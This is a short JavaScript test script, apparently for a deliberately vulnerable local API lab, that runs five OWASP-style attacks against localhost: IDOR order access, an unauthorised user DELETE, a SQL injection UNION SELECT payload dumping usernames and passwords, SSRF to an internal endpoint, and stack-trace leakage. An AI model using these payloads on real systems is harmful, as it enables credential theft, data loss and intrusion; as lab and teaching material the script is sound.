async function runTests() {
  console.log('--- TEST 1: BOLA / IDOR (Bob consultando pedido de Alice #1) ---');
  let res = await fetch('http://localhost:3000/orders/1', {
    headers: { 'Authorization': 'Bearer token-bob-789' }
  });
  console.log('Status:', res.status);
  console.log('Order data:', await res.json());

  console.log('\n--- TEST 2: Broken Function Level Auth (Bob borrando usuario #4) ---');
  res = await fetch('http://localhost:3000/users/4', {
    method: 'DELETE',
    headers: { 'Authorization': 'Bearer token-bob-789' }
  });
  console.log('Status DELETE:', res.status); // 204

  console.log('\n--- TEST 3: SQL Injection (Extracción UNION SELECT) ---');
  const payload = "' UNION SELECT id, username || ' : ' || password, role, 0, 0, email FROM users --";
  res = await fetch(`http://localhost:3000/products/search?q=${encodeURIComponent(payload)}`);
  console.log('SQLi Results:', await res.json());

  console.log('\n--- TEST 4: SSRF (Importar avatar apuntando a /internal/system-info) ---');
  res = await fetch('http://localhost:3000/avatar/import', {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'Authorization': 'Bearer token-bob-789'
    },
    body: JSON.stringify({ url: 'http://localhost:3000/internal/system-info' })
  });
  console.log('SSRF Import response:', await res.json());

  console.log('\n--- TEST 4.1: Leer contenido exfiltrado vía SSRF en /avatar/3 ---');
  res = await fetch('http://localhost:3000/avatar/3');
  console.log('Avatar Content (SSRF leaked):', (await res.text()).substring(0, 300) + '...');

  console.log('\n--- TEST 5: Error Handling (Fuga de Stack Trace) ---');
  res = await fetch('http://localhost:3000/api/trigger-error');
  console.log('Status 500:', res.status);
  const errJson = await res.json();
  console.log('Error message:', errJson.error);
  console.log('Stack trace expuesto (muestra):', errJson.stack.split('\n').slice(0, 3).join('\n'));
}

runTests().catch(console.error);
